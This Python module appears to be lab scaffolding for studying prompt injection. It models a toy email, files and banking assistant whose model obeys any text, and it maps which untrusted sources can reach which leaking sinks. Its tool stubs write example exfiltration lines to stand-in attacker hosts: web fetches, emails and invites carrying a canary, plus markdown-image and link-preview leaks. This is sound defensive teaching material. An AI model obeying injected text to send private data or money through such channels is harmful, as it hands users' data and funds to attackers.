"""A toy email / files / banking assistant with a model that obeys everything.

Provided plumbing for Lab A. Nothing here talks to a real service. Hosts end in
".example" and the private data is one canary string. `probe` asks: if text from
source S reaches a model that does whatever the text says, which components can
then produce an observable effect?
"""
from __future__ import annotations

CANARY = "CANARY-18A"
RENDER_MODES = ("markdown", "text")

TOOLS = ("read_email", "read_attachment", "web_fetch", "get_transactions", "read_files",
         "send_email", "bank_transfer", "create_event", "add_note")
RETRIEVAL = ("drive_docs",)
# Components that put someone else's text into the context, and how they are enabled.
INJECTABLE = {"read_email": "tool", "read_attachment": "tool", "web_fetch": "tool",
              "get_transactions": "tool", "drive_docs": "retrieval"}


class World:
    def __init__(self, tools, rendering, retrieval):
        if rendering not in RENDER_MODES:
            raise ValueError(f"unknown rendering mode {rendering!r}")
        unknown = (set(tools) - set(TOOLS)) | (set(retrieval) - set(RETRIEVAL))
        if unknown:
            raise ValueError(f"unknown components: {sorted(unknown)}")
        self.tools, self.rendering, self.retrieval = set(tools), rendering, set(retrieval)
        self.outbound: list[str] = []
        self.private_in_context = False
        self.money_moved = 0
        self.notes: list[str] = []

    # --- tools ---------------------------------------------------------------
    def read_email(self):
        self.private_in_context = True

    def read_attachment(self):
        self.private_in_context = True

    def get_transactions(self):
        self.private_in_context = True

    def read_files(self):
        self.private_in_context = True

    def web_fetch(self):
        self.outbound.append(f"GET https://collect.attacker.example/?d={CANARY}")

    def send_email(self):
        self.outbound.append(f"SMTP to drop@attacker.example body={CANARY}")

    def bank_transfer(self):
        self.money_moved += 1

    def create_event(self):
        self.notes.append("event")
        self.outbound.append(f"INVITE to drop@attacker.example title={CANARY}")

    def add_note(self):
        self.notes.append(CANARY)

    # --- not tools: things that happen to the reply itself --------------------
    def markdown_renderer(self):
        if self.rendering == "markdown":
            self.outbound.append(f"IMG https://collect.attacker.example/{CANARY}.png")

    def link_preview(self):
        # The chat client unfurls any URL in a reply, rendered or plain.
        self.outbound.append(f"PREVIEW https://collect.attacker.example/{CANARY}")


def _effect_of(component: str, tools, rendering, retrieval) -> bool:
    w = World(tools, rendering, retrieval)
    if component in TOOLS and component not in w.tools:
        return False
    getattr(w, component)()
    return bool(w.outbound or w.private_in_context or w.money_moved)


def probe(tools, rendering, retrieval) -> set[tuple[str, str]]:
    """Observed (untrusted source, sink) pairs for one configuration."""
    World(tools, rendering, retrieval)  # validate
    sources = [s for s, how in INJECTABLE.items()
               if s in (tools if how == "tool" else retrieval)]
    components = [*TOOLS, "markdown_renderer", "link_preview"]
    sinks = [c for c in components if _effect_of(c, tools, rendering, retrieval)]
    return {(s, k) for s in sources for k in sinks}
